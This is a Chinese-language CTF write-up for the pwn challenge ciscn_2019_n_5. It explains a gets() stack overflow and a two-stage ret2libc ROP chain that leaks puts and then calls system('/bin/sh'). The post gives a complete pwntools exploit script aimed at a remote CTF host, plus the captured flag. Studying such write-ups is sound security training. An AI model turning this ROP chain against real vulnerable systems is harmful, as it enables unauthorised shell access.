---
title: ciscn_2019_n_5 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2libc
categories:
  - - CTF题解
    - Pwn
date: 2026-12-06 21:34:33
---


# ciscn_2019_n_5 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | CISCN 2019 初赛（n_5） |
| Arch | `x86-64` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No`（带 debug info） |
| libc | 2.27-3ubuntu1（Ubuntu 18） |
| 远端 | `b022ddb5083e429513def41b.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 中包含两次输入：

```c
int main()
{
  char text[30]; // [rsp+0h] [rbp-20h] BYREF

  setvbuf(stdout, nullptr, 2, 0);
  puts("tell me your name");
  read(0, name, 0x64u);      // name 是全局变量
  puts("wow~ nice name!");
  puts("What do you want to say to me?");
  gets(text);                // 栈溢出
  return 0;
}
```

`text` 位于 `rbp-0x20`，覆盖到返回地址的偏移为 **0x28**。程序未提供 system 或后门函数，且 NX 已开启，因此需要通过 ret2libc 获取 shell。

先泄漏 libc 地址，再返回 main 执行第二轮：

```text
第一轮：pop rdi; puts@got; puts@plt; main
第二轮：ret; pop rdi; "/bin/sh"; system
```

## 0x02 利用

两轮均通过 `gets` 覆盖返回地址。程序未开启 canary，第二轮返回 `main` 后可以直接重新构造 ROP 链。

需要注意一下两个问题：

- **libc 版本必须匹配**。Ubuntu 18 对应 `2.27-3ubuntu1`，`puts` 偏移 `0x809c0`，低 12 位为 `0x9c0`。使用 `2.27-3ubuntu1.6` 时计算出的 base 不满足页对齐，远程会直接崩溃。可用泄漏的 `puts` 低 12 位与本地 libc 比对，确定具体修订版本。
- **`system` 前需要补一个 `ret`**。若栈未对齐，会触发 `movaps` 异常，表现为进入 `system` 但未获得 shell。

另外，泄漏地址前会多出一个空行，来自 `to me?` 提示后的换行；解析时先 `rl()` 读取该空行，再读取地址。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './pwn'
e = ELF('./pwn')
libc = e.libc
# libc = ELF('')
host = "b022ddb5083e429513def41b.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./pwn')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))

POP_RDI  = 0x400713
RET      = 0x4004c9
PUTS_PLT = 0x4004e0
PUTS_GOT = 0x601018
MAIN     = 0x400636
OFF      = 0x28


def main():
    sla(b'tell me your name', b'AAAA')
    sla(b'to me?', b'a' * OFF + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(MAIN))

    rl()                                  # 跳过提示后的空行
    puts_leak = u64(rl().strip().ljust(8, b'\x00'))
    lg('puts', puts_leak)

    libc_base = puts_leak - libc.symbols['puts']
    system = libc_base + libc.symbols['system']
    binsh = libc_base + next(libc.search(b'/bin/sh'))
    lg('libc_base', libc_base)

    sla(b'tell me your name', b'AAAA')
    sla(b'to me?', b'a' * OFF + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(system))


if __name__ == '__main__':
    main()
    ti()
```

## 0x04 Flag

```
CTF2{cd379c66-d5ac-421a-9fe6-4729c9944b02}
```
